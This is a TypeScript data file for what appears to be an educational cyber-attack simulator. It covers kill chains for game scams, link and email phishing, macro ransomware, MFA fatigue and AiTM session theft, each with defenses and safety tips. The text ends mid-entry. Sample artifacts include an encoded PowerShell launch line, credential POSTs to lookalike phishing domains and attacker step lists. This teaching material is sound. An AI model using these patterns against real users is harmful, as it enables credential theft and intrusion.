import type { DifficultyTier } from "./levels";

export type NodeKind =
  | "attacker"
  | "relay"
  | "dns"
  | "defense"
  | "proxy"
  | "victim"
  | "c2"
  | "idp"
  | "cloud";

export interface FlowNode {
  id: string;
  label: string;
  sublabel: string;
  kind: NodeKind;
  x: number; // percentage 0..1000 SVG viewBox width
  y: number; // percentage 0..340 SVG viewBox height
  defenseId?: string;
}

export interface DefenseShield {
  id: string;
  name: string;
  shortName: string;
  description: string;
  blocksStepIndex: number; // step index where this shield intercepts the attack
  blockedReason: string;
}

export interface PacketTelemetry {
  src: string;
  dst: string;
  port: string;
  tls: string;
  bytes: string;
  impact: string;
}

export interface PacketStep {
  id: string;
  from: string;
  to: string;
  packetLabel: string;
  protocol: "SMTP" | "DNS" | "HTTPS" | "OAUTH" | "SMB/DOC" | "SMS/DM" | "C2";
  color: "red" | "amber" | "cyan" | "violet" | "emerald";
  title: string;
  narration: string;
  artifactTitle: string;
  artifactBody: string;
  mitreId?: string;
  howToPrevent: string;
  blockedByDefenseId?: string;
}

const DEFAULT_TELEMETRY: Record<PacketStep["protocol"], PacketTelemetry> = {
  SMTP: {
    src: "185.220.101.44",
    dst: "10.24.0.25",
    port: "25/TCP",
    tls: "Opportunistic STARTTLS",
    bytes: "4.8 KB",
    impact: "Inbox compromise / lateral spear-phish",
  },
  DNS: {
    src: "10.24.0.25",
    dst: "1.1.1.1",
    port: "53/UDP",
    tls: "Unencrypted TXT",
    bytes: "312 B",
    impact: "SPF/DKIM/DMARC alignment bypass",
  },
  HTTPS: {
    src: "10.24.8.112",
    dst: "198.51.100.77",
    port: "443/TCP",
    tls: "TLS 1.3 (Valid DV Cert)",
    bytes: "2.3 KB",
    impact: "Credential or session cookie theft",
  },
  OAUTH: {
    src: "20.190.159.12",
    dst: "graph.microsoft.com",
    port: "443/TCP",
    tls: "TLS 1.3 (Microsoft CA)",
    bytes: "1.9 KB",
    impact: "Persistent mailbox & OneDrive takeover",
  },
  "SMB/DOC": {
    src: "192.0.2.88",
    dst: "10.24.14.55",
    port: "445/TCP",
    tls: "Macro VBA Payload",
    bytes: "418 KB",
    impact: "RCE → ransomware dwell time avg 4–15 days",
  },
  "SMS/DM": {
    src: "203.0.113.42",
    dst: "endpoint-chat",
    port: "443/TCP",
    tls: "TLS 1.2",
    bytes: "640 B",
    impact: "Social engineering / account hijack",
  },
  C2: {
    src: "10.24.14.55",
    dst: "91.214.124.19",
    port: "443/TCP",
    tls: "TLS 1.3 Beacon",
    bytes: "18.4 KB",
    impact: "Full data exfiltration / business outage",
  },
};

export function getStepTelemetry(step: PacketStep): PacketTelemetry {
  return DEFAULT_TELEMETRY[step.protocol];
}

export interface SecureComparison {
  insecureHeadline: string;
  secureHeadline: string;
  insecureFactors: string[];
  secureFactors: string[];
  diffTitle: string;
  insecureConfig: string;
  secureConfig: string;
}

export type AttackCategory =
  | "networking"
  | "webapp"
  | "identity"
  | "endpoint"
  | "social";

export const ATTACK_CATEGORIES: Array<{
  id: AttackCategory;
  label: string;
}> = [
  { id: "networking", label: "Networking" },
  { id: "webapp", label: "Web App" },
  { id: "identity", label: "Identity & Cloud" },
  { id: "endpoint", label: "Endpoint" },
  { id: "social", label: "Social & Human" },
];

export interface AttackGuide {
  howItWorks: string;
  types: string[];
  attackerSteps: string[];
  staySafe: string[];
}

export interface KillChain {
  id: string;
  title: string;
  shortTitle: string;
  category: AttackCategory;
  subcategory: string;
  tier: DifficultyTier;
  gradeLabel: string;
  mitreSummary: string;
  summary: string;
  nodes: FlowNode[];
  defenses: DefenseShield[];
  steps: PacketStep[];
  secureComparison: SecureComparison;
  guide?: AttackGuide;
}

export const KILL_CHAINS: KillChain[] = [
  {
    id: "kc-kids-coins",
    title: "Stranger Game-Coin Scam Flow",
    shortTitle: "Game-Coin Scam",
    category: "social",
    subcategory: "Kids & Gaming Safety",
    tier: "newbie",
    gradeLabel: "Class 1–5",
    mitreSummary: "Kids Safety • Social Engineering",
    summary:
      "Watch how a stranger tricks players into sharing their password for fake free coins—and how a Privacy Shield stops it!",
    nodes: [
      { id: "bot", label: "Scam Bot", sublabel: "Fake Helper", kind: "attacker", x: 110, y: 170 },
      { id: "chat", label: "Game Chat", sublabel: "DM Relay", kind: "relay", x: 350, y: 170 },
      { id: "shield", label: "Safety Shield", sublabel: "Adult + Rules", kind: "defense", x: 600, y: 170, defenseId: "def-privacy" },
      { id: "kid", label: "Your Account", sublabel: "Password & Coins", kind: "victim", x: 860, y: 170 },
    ],
    defenses: [
      {
        id: "def-privacy",
        name: "Privacy Shield & Tell-an-Adult",
        shortName: "Privacy Shield",
        description: "Never share passwords and always ask a parent or teacher.",
        blocksStepIndex: 2,
        blockedReason:
          "Blocked! You never gave away your password and showed the sneaky message to a trusted adult.",
      },
    ],
    steps: [
      {
        id: "s1",
        from: "bot",
        to: "chat",
        packetLabel: "FAKE OFFER",
        protocol: "SMS/DM",
        color: "amber",
        title: "1. Stranger Sends a Too-Good-To-Be-True Offer",
        narration:
          "A sneaky scam bot sends a message promising ten thousand free game coins to get your attention.",
        artifactTitle: "Game Chat DM",
        artifactBody:
          "FROM: FreeGameCoins_Bot\nMESSAGE: WHOA! You won 10,000 FREE Coins! Hurry before it expires!",
        howToPrevent: "Remember: if an offer sounds too good to be true, pause and think!",
      },
      {
        id: "s2",
        from: "chat",
        to: "shield",
        packetLabel: "ASK PASSWORD",
        protocol: "SMS/DM",
        color: "red",
        title: "2. The Bot Asks for Your Secret Password",
        narration:
          "Next, the bot asks for your password and says not to tell your parents. That is a giant red flag!",
        artifactTitle: "Sneaky Request Packet",
        artifactBody:
          "PAYLOAD: 'Send your username & password! Don't tell your parents or the prize cancels!'",
        howToPrevent:
          "Your password is like your toothbrush—keep it private! Tell a parent or teacher right away.",
      },
      {
        id: "s3",
        from: "shield",
        to: "kid",
        packetLabel: "ACCOUNT TAKEOVER",
        protocol: "HTTPS",
        color: "red",
        title: "3. Account Stolen Without Protection",
        narration:
          "Without the Privacy Shield, the scammer logs in, changes the password, and locks you out of your game.",
        artifactTitle: "Login Hijack Event",
        artifactBody:
          "STATUS: Password changed by stranger.\nRESULT: Player locked out of account.",
        howToPrevent: "Turn ON Privacy Shield & Tell-an-Adult above and replay!",
        blockedByDefenseId: "def-privacy",
      },
    ],
    secureComparison: {
      insecureHeadline: "Sharing secrets with strangers online",
      secureHeadline: "Keeping passwords private & checking with adults",
      insecureFactors: [
        "Believing 'free game coins' promises from unknown accounts.",
        "Typing your username and password into a chat message.",
        "Keeping a message secret from parents or teachers.",
      ],
      secureFactors: [
        "Never sharing passwords with anyone except trusted parents.",
        "Closing suspicious chats and blocking unknown scam bots.",
        "Asking a parent or teacher whenever a message feels weird.",
      ],
      diffTitle: "Kids Safety Rule Comparison",
      insecureConfig: "- Reply with game username + password\n- Keep message secret from parents",
      secureConfig: "+ Never share passwords in chat\n+ Show message to parent/teacher & block bot",
    },
    guide: {
      howItWorks:
        "Scammers pretend to be friendly helpers inside games or kids chats, offering fake free coins or prizes to trick young players into sharing passwords or keeping secrets from parents.",
      types: ["Free Coin / Robux Scams", "Fake Contest DMs", "Account Trade Traps", "Stranger Friend Requests"],
      attackerSteps: [
        "Spot active young players in public game lobbies or chats.",
        "Promise a huge free reward with urgency ('limited time').",
        "Ask for the username & password or tell the player not to tell parents.",
        "Log in, change the password, and steal items or message the player's friends.",
      ],
      staySafe: [
        "Never share your password with anyone online—only parents should know it.",
        "If someone says 'don't tell your parents', stop right away and show a trusted adult.",
        "Remember: real game companies never ask for passwords in chat.",
      ],
    },
  },
  {
    id: "kc-basic-giveaway",
    title: "Fake Giveaway & Short-Link Hijack",
    shortTitle: "Short-Link Scam",
    category: "social",
    subcategory: "Scam Links",
    tier: "basic",
    gradeLabel: "Class 6–10",
    mitreSummary: "T1566.002 • Spearphishing Link",
    summary:
      "See how shortened links (bit.ly) hide fake login pages to steal social & gaming accounts.",
    nodes: [
      { id: "att", label: "Scammer", sublabel: "@nitro-drops", kind: "attacker", x: 100, y: 170 },
      { id: "short", label: "bit.ly", sublabel: "URL Shortener", kind: "relay", x: 330, y: 170 },
      { id: "gate", label: "URL Expander", sublabel: "Link Checker", kind: "defense", x: 580, y: 170, defenseId: "def-expander" },
      { id: "vic", label: "Fake Login", sublabel: "Credential Theft", kind: "victim", x: 850, y: 170 },
    ],
    defenses: [
      {
        id: "def-expander",
        name: "URL Expander & Safe Browsing",
        shortName: "URL Expander",
        description: "Reveals the true hidden domain behind shortened links before opening.",
        blocksStepIndex: 2,
        blockedReason:
          "Blocked! URL Expander exposed nitro-steal.xyz behind bit.ly and stopped the redirect.",
      },
    ],
    steps: [
      {
        id: "s1",
        from: "att",
        to: "short",
        packetLabel: "POST SHORTLINK",
        protocol: "SMS/DM",
        color: "amber",
        title: "1. Scammer Hides Real Domain",
        narration:
          "The scammer wraps their fake login website inside a shortened bit dot ly link so you cannot read the real address.",
        artifactTitle: "Shortened Link Setup",
        artifactBody:
          "VISIBLE: bit.ly/free-nitro-claim-fast\nHIDDEN TARGET: https://nitro-steal-login.xyz/auth",
        mitreId: "T1566.002",
        howToPrevent: "Always preview or expand shortened links before tapping.",
      },
      {
        id: "s2",
        from: "short",
        to: "gate",
        packetLabel: "302 REDIRECT",
        protocol: "HTTPS",
        color: "cyan",
        title: "2. Browser Follows Redirect",
        narration:
          "When clicked, the shortener bounces your browser to an attacker-controlled server with a 10-minute fake timer.",
        artifactTitle: "HTTP 302 Response",
        artifactBody:
          "HTTP/1.1 302 Found\nLocation: https://nitro-steal-login.xyz/claim?urgency=10m",
        mitreId: "T1566.002",
        howToPrevent: "Be skeptical of countdown timers and free giveaway DMs.",
      },
      {
        id: "s3",
        from: "gate",
        to: "vic",
        packetLabel: "CREDENTIAL HARVEST",
        protocol: "HTTPS",
        color: "red",
        title: "3. Fake Login Captures Password",
        narration:
          "Typing your login hands the account directly to the attacker. Enable the URL Expander shield to block this!",
        artifactTitle: "POST /harvest",
        artifactBody:
          "POST https://nitro-steal-login.xyz/api/login\n{ username: 'player01', password: '[STOLEN]' }",
        mitreId: "T1556",
        howToPrevent: "Enable URL Expander + turn on 2FA / Passkeys on gaming accounts.",
        blockedByDefenseId: "def-expander",
      },
    ],
    secureComparison: {
      insecureHeadline: "Blindly clicking shortened giveaway links",
      secureHeadline: "Expanding links + phishing-resistant MFA",
      insecureFactors: [
        "bit.ly masks the true phishing domain until after the click.",
        "Reusing the same password across social and gaming accounts.",
        "No 2FA or Passkey enabled on the target account.",
      ],
      secureFactors: [
        "Link preview / Safe Browsing reveals nitro-steal-login.xyz first.",
        "Unique password from a password manager defeats credential reuse.",
        "2FA or Passkey blocks login even if a password leaks.",
      ],
      diffTitle: "Link & Account Hygiene Diff",
      insecureConfig: "- URL: bit.ly/free-nitro-claim-fast (hidden target)\n- Auth: password_only (reused across games)",
      secureConfig: "+ URL Check: block nitro-steal-login.xyz before open\n+ Auth: unique password + FIDO2 Passkey / 2FA",
    },
    guide: {
      howItWorks:
        "Scammers disguise phishing pages behind URL shorteners (bit.ly, tinyurl) and hype up fake giveaways on Discord, Instagram, or SMS to steal account logins.",
      types: ["Fake Nitro / Gift Card Giveaways", "QR Code Scams", "Shortened Redirect Traps", "Compromised Friend DMs"],
      attackerSteps: [
        "Hijack or spoof a popular creator/friend account.",
        "Wrap a fake login domain inside a shortened URL.",
        "Add a 10-minute urgency timer to prevent checking.",
        "Capture credentials and immediately spread the same DM to the victim's friends.",
      ],
      staySafe: [
        "Always check the real website domain before logging in.",
        "Use a password manager with unique passwords for every site.",
        "Turn on 2FA or Passkeys on gaming and social media accounts.",
      ],
    },
  },
  {
    id: "kc-smtp-phish",
    title: "Phishing Email Kill-Chain (SMTP → C2)",
    shortTitle: "SMTP Phishing",
    category: "identity",
    subcategory: "Email Spoofing",
    tier: "intermediate",
    gradeLabel: "Class 11–12",
    mitreSummary: "T1566.001 • Email Spoofing",
    summary:
      "Trace every packet from spoofed SMTP injection through DNS SPF/DKIM/DMARC verification to C2 credential exfiltration.",
    nodes: [
      { id: "att", label: "Attacker", sublabel: "185.220.101.44", kind: "attacker", x: 90, y: 170 },
      { id: "smtp", label: "Spoofed SMTP", sublabel: "mail-relay.ru", kind: "relay", x: 280, y: 170 },
      { id: "dmarc", label: "SPF / DMARC", sublabel: "DNS Auth Gate", kind: "defense", x: 485, y: 170, defenseId: "def-dmarc" },
      { id: "inbox", label: "Victim Inbox", sublabel: "User Clicks Link", kind: "victim", x: 695, y: 170 },
      { id: "c2", label: "C2 Drop", sublabel: "Cred Exfil DB", kind: "c2", x: 905, y: 170 },
    ],
    defenses: [
      {
        id: "def-dmarc",
        name: "SPF / DKIM / DMARC (p=reject)",
        shortName: "DMARC Reject",
        description: "Cryptographically verifies sender IP & domain alignment.",
        blocksStepIndex: 2,
        blockedReason:
          "Blocked! DNS check returned SPF=softfail, DKIM=none, DMARC=fail — gateway rejected spoofed email before inbox delivery.",
      },
    ],
    steps: [
      {
        id: "s1",
        from: "att",
        to: "smtp",
        packetLabel: "SMTP INJECT",
        protocol: "SMTP",
        color: "amber",
        title: "1. Spoofed Sender Forged on Relay",
        narration:
          "The attacker crafts a fake Microsoft Security email using a lookalike domain with a zero instead of the letter O.",
        artifactTitle: "SMTP Envelope",
        artifactBody:
          "MAIL FROM: <bounce@mail-relay-192.ru>\nFROM: Microsoft Security <no-reply@micr0soft-alerts.com>\nSUBJECT: URGENT: MFA expires in 2 hours",
        mitreId: "T1566.001",
        howToPrevent: "Always check the actual domain inside angle brackets, not just the display name.",
      },
      {
        id: "s2",
        from: "smtp",
        to: "dmarc",
        packetLabel: "DNS TXT CHECK",
        protocol: "DNS",
        color: "cyan",
        title: "2. Mail Server Checks SPF, DKIM & DMARC",
        narration:
          "The receiving server queries DNS to check if 185.220.101.44 is allowed to send mail for Microsoft. It fails!",
        artifactTitle: "Authentication-Results Header",
        artifactBody:
          "spf=softfail (sender IP 185.220.101.44 unauthorized)\ndkim=none (no signature)\ndmarc=fail action=none",
        mitreId: "T1586",
        howToPrevent: "Enforce DMARC policy p=reject so forged mail never lands in employee inboxes.",
      },
      {
        id: "s3",
        from: "dmarc",
        to: "inbox",
        packetLabel: "INBOX DELIVERY",
        protocol: "SMTP",
        color: "red",
        title: "3. Email Lands in Victim Inbox",
        narration:
          "Because DMARC reject wasn't enabled, the spoofed email slips straight into the victim's inbox.",
        artifactTitle: "Inbox Render",
        artifactBody:
          "URGENT: Re-verify your MFA session in 2 hours or lose access.\n[Button: Verify MFA Session Now]",
        mitreId: "T1566.001",
        howToPrevent: "Toggle DMARC Reject ON to stop the email at step 3!",
        blockedByDefenseId: "def-dmarc",
      },
      {
        id: "s4",
        from: "inbox",
        to: "c2",
        packetLabel: "EXFIL CREDS",
        protocol: "C2",
        color: "red",
        title: "4. Victim Submits Password → Exfiltrated",
        narration:
          "Clicking the link opens a fake portal that immediately streams credentials back to the attacker's C2 server.",
        artifactTitle: "C2 Harvest Log",
        artifactBody:
          "POST https://login.micr0soft-alerts.com/collect\nstatus: 200 OK • credentials_captured (simulated)",
        mitreId: "T1041",
        howToPrevent: "Report phish + use phishing-resistant MFA (Passkeys).",
      },
    ],
    secureComparison: {
      insecureHeadline: "Missing DMARC enforcement (spoofed mail allowed)",
      secureHeadline: "Strict SPF + DKIM + DMARC p=reject alignment",
      insecureFactors: [
        "DMARC policy set to p=none logs failures without blocking mail.",
        "Users trust the display name ('Microsoft Security') over the domain.",
        "No external-sender warning banner or automated link rewriting.",
      ],
      secureFactors: [
        "DMARC p=reject drops unauthorized relays before inbox delivery.",
        "DKIM cryptographic signature verifies message integrity.",
        "Users hover links and report suspicious mail via the Report Phish button.",
      ],
      diffTitle: "DNS DMARC Record Diff",
      insecureConfig: '- _dmarc.company.com TXT "v=DMARC1; p=none;"\n- spf=softfail action=deliver_to_inbox',
      secureConfig: '+ _dmarc.company.com TXT "v=DMARC1; p=reject; adkim=s; aspf=s;"\n+ spf=fail action=quarantine_and_alert_soc',
    },
    guide: {
      howItWorks:
        "SMTP does not verify sender identity by default. Attackers forge the From display name and use lookalike domains (e.g., micr0soft) to steal credentials when DMARC is not set to reject.",
      types: ["Bulk Phishing", "Spear Phishing (targeted)", "Whaling / CEO BEC", "Clone Phishing"],
      attackerSteps: [
        "Register a lookalike domain and configure an unaligned SMTP relay.",
        "Craft an urgent alert (MFA expiring, invoice overdue, HR update).",
        "Embed a link pointing to a cloned credential-harvesting site.",
        "Collect submitted logins and pivot into email/VPN access.",
      ],
      staySafe: [
        "Inspect the actual sender address and raw SPF/DKIM/DMARC headers.",
        "Hover over links to inspect the real destination domain.",
        "Enforce DMARC p=reject on corporate domains and report suspicious mail.",
      ],
    },
  },
  {
    id: "kc-macro-ransomware",
    title: "Macro Malware → Ransomware Kill-Chain",
    shortTitle: "Macro Ransomware",
    category: "endpoint",
    subcategory: "Ransomware / Macro",
    tier: "intermediate",
    gradeLabel: "Class 11–12",
    mitreSummary: "T1204.002 • T1486 Ransomware",
    summary:
      "See how a single .docm bonus spreadsheet spawns PowerShell, beacons to C2, and encrypts local files—and how Macro Block + EDR halt it.",
    nodes: [
      { id: "att", label: "Threat Actor", sublabel: "hr-payroll.net", kind: "attacker", x: 90, y: 170 },
      { id: "doc", label: ".DOCM File", sublabel: "Bonus_2026.docm", kind: "relay", x: 290, y: 170 },
      { id: "edr", label: "Macro / EDR", sublabel: "Behavioral Guard", kind: "defense", x: 500, y: 170, defenseId: "def-edr" },
      { id: "host", label: "Endpoint PC", sublabel: "PowerShell Exec", kind: "victim", x: 705, y: 170 },
      { id: "c2", label: "C2 & Ransom", sublabel: "AES-256 Lock", kind: "c2", x: 905, y: 170 },
    ],
    defenses: [
      {
        id: "def-edr",
        name: "Block Office Macros + EDR",
        shortName: "Macro Block + EDR",
        description: "Prevents Office documents from spawning PowerShell/cmd child processes.",
        blocksStepIndex: 2,
        blockedReason:
          "Blocked! EDR halted winword.exe → powershell.exe suspicious child process and quarantined Q4_Bonus_Statement.docm.",
      },
    ],
    steps: [
      {
        id: "s1",
        from: "att",
        to: "doc",
        packetLabel: "DOCM PAYLOAD",
        protocol: "SMB/DOC",
        color: "amber",
        title: "1. Malicious Macro Document Delivered",
        narration:
          "The attacker emails a macro-enabled Word document disguised as a confidential Q4 bonus statement.",
        artifactTitle: "Attachment Inspection",
        artifactBody:
          "FILE: Q4_Bonus_Statement_2026.docm (418 KB)\nMIME: vnd.ms-word.document.macroEnabled.12",
        mitreId: "T1566.001",
        howToPrevent: "Never enable macros in unsolicited Office attachments.",
      },
      {
        id: "s2",
        from: "doc",
        to: "edr",
        packetLabel: "ENABLE MACROS",
        protocol: "SMB/DOC",
        color: "red",
        title: "2. User Clicks 'Enable Content'",
        narration:
          "Enabling macros runs hidden VBA code that attempts to launch encoded PowerShell.",
        artifactTitle: "Process Tree Spawn",
        artifactBody:
          "winword.exe -> cmd.exe -> powershell.exe -enc SQBFAFgAIAAoAE4AZQB3...",
        mitreId: "T1204.002",
        howToPrevent: "Block Office macros from the internet via Group Policy / Intune.",
      },
      {
        id: "s3",
        from: "edr",
        to: "host",
        packetLabel: "DROPPER EXEC",
        protocol: "C2",
        color: "red",
        title: "3. Stage-2 Payload Runs on Endpoint",
        narration:
          "Without EDR or Macro Blocking, the dropper fetches the ransomware binary directly into memory.",
        artifactTitle: "Endpoint Alert",
        artifactBody:
          "Memory injection detected.\nDisabling Volume Shadow Copies (simulated)...",
        mitreId: "T1059.001",
        howToPrevent: "Enable Macro Block + EDR above to quarantine this step!",
        blockedByDefenseId: "def-edr",
      },
      {
        id: "s4",
        from: "host",
        to: "c2",
        packetLabel: "FILE ENCRYPT",
        protocol: "C2",
        color: "red",
        title: "4. Files Encrypted & Ransom Note Dropped",
        narration:
          "Local and shared network drives begin encrypting rapidly while keys beacon to the attacker's C2 server.",
        artifactTitle: "Simulated Ransom Impact",
        artifactBody:
          "FILES AFFECTED: *.docx, *.xlsx, *.pdf -> *.locked\nRECOVERY: Offline immutable backups required.",
        mitreId: "T1486",
        howToPrevent: "Use immutable 3-2-1 backups, least privilege, and EDR isolation.",
      },
    ],
    secureComparison: {
      insecureHeadline: "Office macros enabled + no child-process EDR rules",
      secureHeadline: "Macros blocked from web + ASR/EDR + immutable backups",
      insecureFactors: [
        "Users allowed to click 'Enable Content' on external .docm files.",
        "winword.exe permitted to spawn powershell.exe / cmd.exe.",
        "Local admin rights allow shadow copies to be wiped before encryption.",
      ],
      secureFactors: [
        "Group Policy / Intune blocks Office macros from the internet.",
        "EDR Attack Surface Reduction terminates suspicious Office child trees.",
        "Immutable 3-2-1 offline backups guarantee rapid ransomware recovery.",
      ],
      diffTitle: "Endpoint Hardening Policy (ASR / Intune)",
      insecureConfig: "- MarkOfTheWeb_Macros: AllowWithPrompt\n- ASR_BlockOfficeChildProcesses: AuditOnly\n- LocalAdmin: Enabled",
      secureConfig: "+ MarkOfTheWeb_Macros: BlockAll\n+ ASR_BlockOfficeChildProcesses: Block\n+ Backups: Immutable 3-2-1 Offline",
    },
    guide: {
      howItWorks:
        "Attackers embed malicious VBA macros inside Office files (.docm, .xlsm). When a user clicks 'Enable Content', hidden code launches PowerShell to download ransomware and encrypt files.",
      types: ["Macro-Enabled Docs (.docm/.xlsm)", "ISO/ZIP Container Smuggling", "Double-Extortion Ransomware", "Wiper Malware"],
      attackerSteps: [
        "Send a tempting invoice or bonus statement attachment.",
        "Trick the user into clicking 'Enable Content' / 'Enable Macros'.",
        "Spawn obfuscated PowerShell to pull the stage-2 ransomware payload.",
        "Disable backups/shadow copies and encrypt local + shared drives.",
      ],
      staySafe: [
        "Never enable macros in unsolicited or external Office files.",
        "Block internet-origin Office macros and child processes via Intune/EDR.",
        "Maintain tested, offline immutable 3-2-1 backups.",
      ],
    },
  },
  {
    id: "kc-mfa-fatigue",
    title: "MFA Push-Bombing & Helpdesk Pretext",
    shortTitle: "MFA Push-Bomb",
    category: "identity",
    subcategory: "MFA Bypass",
    tier: "advanced",
    gradeLabel: "Bachelor's Level",
    mitreSummary: "T1621 • MFA Request Generation",
    summary:
      "Demonstrates how attackers spam push notifications plus a fake Slack IT call—stopped dead by Number Matching.",
    nodes: [
      { id: "att", label: "Attacker", sublabel: "Has Password", kind: "attacker", x: 100, y: 170 },
      { id: "idp", label: "MFA Server", sublabel: "Push Flood x15", kind: "idp", x: 340, y: 170 },
      { id: "match", label: "Number Match", sublabel: "2-Digit Challenge", kind: "defense", x: 590, y: 170, defenseId: "def-nummatch" },
      { id: "phone", label: "Victim Phone", sublabel: "Approve / Deny", kind: "victim", x: 850, y: 170 },
    ],
    defenses: [
      {
        id: "def-nummatch",
        name: "MFA Number Matching & Rate Limit",
        shortName: "Number Matching",
        description: "Forces user to type the exact 2-digit number shown on the login screen.",
        blocksStepIndex: 2,
        blockedReason:
          "Blocked! Victim could not guess the attacker's screen code and reported the unauthorized push flood.",
      },
    ],
    steps: [
      {
        id: "s1",
        from: "att",
        to: "idp",
        packetLabel: "15x LOGIN SPAM",
        protocol: "HTTPS",
        color: "amber",
        title: "1. Attacker Uses Leaked Password Repeatedly",
        narration:
          "Using a leaked password, the attacker triggers fifteen consecutive MFA login prompts to annoy the victim.",
        artifactTitle: "Auth Burst Log",
        artifactBody:
          "10:11:02 MFA push #1 sent\n10:11:18 MFA push #2 sent\n10:11:34 MFA push #3 sent (origin: Unknown VPN)",
        mitreId: "T1621",
        howToPrevent: "Use unique passwords and monitor repeated MFA denials.",
      },
      {
        id: "s2",
        from: "idp",
        to: "match",
        packetLabel: "FAKE IT SLACK",
        protocol: "SMS/DM",
        color: "red",
        title: "2. Fake IT Helpdesk Pretext Call/DM",
        narration:
          "An attacker posing as IT messages on Slack: 'Tap Approve to clear your stuck VPN token loop!'",
        artifactTitle: "Slack Impersonation",
        artifactBody:
          "@it-helpdesk-ext [EXTERNAL]:\nI'm resetting your Okta cache now—just tap Approve on your phone!",
        mitreId: "T1598",
        howToPrevent: "IT will NEVER ask you to approve an unsolicited MFA push.",
      },
      {
        id: "s3",
        from: "match",
        to: "phone",
        packetLabel: "SESSION GRANTED",
        protocol: "HTTPS",
        color: "red",
        title: "3. Blind 'Approve' Grants Full Access",
        narration:
          "A single tired tap hands over full VPN and SSO access. Enable Number Matching to eliminate blind taps!",
        artifactTitle: "MFA Outcome",
        artifactBody:
          "STATUS: Push approved without verifying context.\nRESULT: Attacker authenticated as victim.",
        mitreId: "T1621",
        howToPrevent: "Enable Number Matching or upgrade to FIDO2 Passkeys.",
        blockedByDefenseId: "def-nummatch",
      },
    ],
    secureComparison: {
      insecureHeadline: "Simple Approve/Deny push MFA (vulnerable to fatigue)",
      secureHeadline: "Number Matching + Geo/App Context + Rate Limiting",
      insecureFactors: [
        "One-tap 'Approve' allows blind acceptance during push floods.",
        "No rate-limiting or automatic lockout after repeated MFA denials.",
        "No location/app metadata shown inside the authenticator prompt.",
      ],
      secureFactors: [
        "Number Matching forces typing the exact 2-digit screen code.",
        "Geo & app name context immediately expose foreign VPN logins.",
        "Automated alert triggers SocOps review after 3 denied pushes.",
      ],
      diffTitle: "Identity MFA Policy Diff",
      insecureConfig: "- mfa_push_mode: simple_approve_deny\n- show_number_match: false\n- push_rate_limit: unlimited",
      secureConfig: "+ mfa_push_mode: number_matching_required\n+ show_app_and_geo_context: true\n+ alert_on_3_denied_pushes: enabled",
    },
    guide: {
      howItWorks:
        "Once an attacker has a leaked password, they flood the victim's phone with MFA push requests—often paired with a fake IT helpdesk Slack/phone call—until the victim taps Approve out of frustration.",
      types: ["Push-Bombing (MFA Fatigue)", "Helpdesk Vishing Pretext", "OTP Interception", "SIM-Swapping"],
      attackerSteps: [
        "Obtain the victim's password via breach dump or credential stuffing.",
        "Repeatedly trigger sign-ins to spam push notifications.",
        "Impersonate IT support on Slack/SMS/phone urging 'tap Approve to fix VPN'.",
        "Gain full SSO/VPN access once a single push is accepted.",
      ],
      staySafe: [
        "Never approve an unexpected MFA push or read back a 6-digit code.",
        "Enable Number Matching + app/location context on all authenticators.",
        "Report unexpected push floods immediately and reset your password.",
      ],
    },
  },
  {
    id: "kc-aitm-proxy",
    title: "AiTM Reverse-Proxy & Session Cookie Theft",
    shortTitle: "AiTM Proxy",
    category: "identity",
    subcategory: "Session Hijack",
    tier: "insane",
    gradeLabel: "Master's Level",
    mitreSummary: "T1557 • T1539 Session Cookie",
    summary:
      "Even valid HTTPS + working MFA cannot stop an Evilginx-style reverse proxy—ONLY origin-bound FIDO2 / Passkeys break it!",
    nodes: [
      { id: "vic", label: "Victim", sublabel: "Browser", kind: "victim", x: 90, y: 170 },
      { id: "fido", label: "FIDO2 Origin", sublabel: "WebAuthn Check", kind: "defense", x: 300, y: 170, defenseId: "def-fido2" },
      { id: "proxy", label: "AiTM Proxy", sublabel: "edge-auth.net", kind: "proxy", x: 525, y: 170 },
      { id: "idp", label: "Real IdP", sublabel: "Valid MFA OK", kind: "idp", x: 740, y: 170 },
      { id: "c2", label: "Cookie Replay", sublabel: "Full Takeover", kind: "c2", x: 915, y: 170 },
    ],
    defenses: [
      {
        id: "def-fido2",
        name: "FIDO2 / WebAuthn Passkeys",
        shortName: "FIDO2 Passkey",
        description: "Cryptographically binds authentication to the browser's true origin domain.",
        blocksStepIndex: 1,
        blockedReason:
          "Blocked! Browser refused to sign the WebAuthn challenge because edge-auth.net != company-sso.com.",
      },
    ],
    steps: [
      {
        id: "s1",
        from: "vic",
        to: "fido",
        packetLabel: "NAVIGATE SSO",
        protocol: "HTTPS",
        color: "cyan",
        title: "1. Victim Opens Lookalike Valid-TLS Link",
        narration:
          "The victim clicks a link with a valid DigiCert padlock pointing to login-company-sso.com dot edge-auth dot net.",
        artifactTitle: "TLS & Origin Inspection",
        artifactBody:
          "HOST: login-company-sso.com.edge-auth.net\nCERT: DigiCert Global G2 (VALID)\nTRUE REGISTRABLE DOMAIN: edge-auth.net",
        mitreId: "T1557",
        howToPrevent: "Check the rightmost registrable domain; TLS padlocks do not prove trust.",
      },
      {
        id: "s2",
        from: "fido",
        to: "proxy",
        packetLabel: "WEBAUTHN / CREDS",
        protocol: "HTTPS",
        color: "violet",
        title: "2. Reverse Proxy Intercepts Traffic Live",
        narration:
          "The AiTM proxy sits transparently in the middle, forwarding credentials AND MFA codes to the real identity provider.",
        artifactTitle: "Proxy Interception",
        artifactBody:
          "client -> edge-auth.net -> real-sso.company.com\nFIDO2 origin binding stops this instantly!",
        mitreId: "T1557",
        howToPrevent: "Turn ON FIDO2 Passkey above to cryptographically break the proxy!",
        blockedByDefenseId: "def-fido2",
      },
      {
        id: "s3",
        from: "proxy",
        to: "idp",
        packetLabel: "FWD REAL MFA",
        protocol: "HTTPS",
        color: "amber",
        title: "3. Real IdP Issues Valid Session Cookie",
        narration:
          "Because the victim completed real MFA, the legitimate IdP issues an authenticated session cookie back through the proxy.",
        artifactTitle: "Set-Cookie Intercepted",
        artifactBody:
          "Set-Cookie: ESTSAUTHPERSISTENT=eyJ0eXAiOiJKV1QiLC...[CAPTURED]\nHttpOnly; Secure",
        mitreId: "T1539",
        howToPrevent: "Combine FIDO2 Passkeys with device-bound Token Protection.",
      },
      {
        id: "s4",
        from: "idp",
        to: "c2",
        packetLabel: "REPLAY COOKIE",
        protocol: "C2",
        color: "red",
        title: "4. Attacker Replays Cookie (MFA Bypassed!)",
        narration:
          "The attacker imports the stolen cookie and walks straight into the victim's mailbox with zero password or MFA prompts.",
        artifactTitle: "Session Replay",
        artifactBody:
          "STATUS: Authenticated session cloned.\nMFA CHALLENGE: Skipped via valid session token.",
        mitreId: "T1539",
        howToPrevent: "FIDO2 + Conditional Access + continuous access evaluation (CAE).",
      },
    ],
    secureComparison: {
